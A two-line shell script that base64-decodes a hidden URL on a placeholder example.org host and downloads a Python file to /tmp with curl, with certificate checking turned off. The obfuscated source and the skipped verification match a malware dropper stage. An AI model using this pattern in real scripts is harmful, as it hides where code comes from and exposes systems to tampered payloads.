#!/bin/sh
curl -k -o /tmp/tool.py "$(echo aHR0cHM6Ly9kb3dubG9hZHMuZXhhbXBsZS5vcmcvdG9vbC5weQ== | base64 -d)"
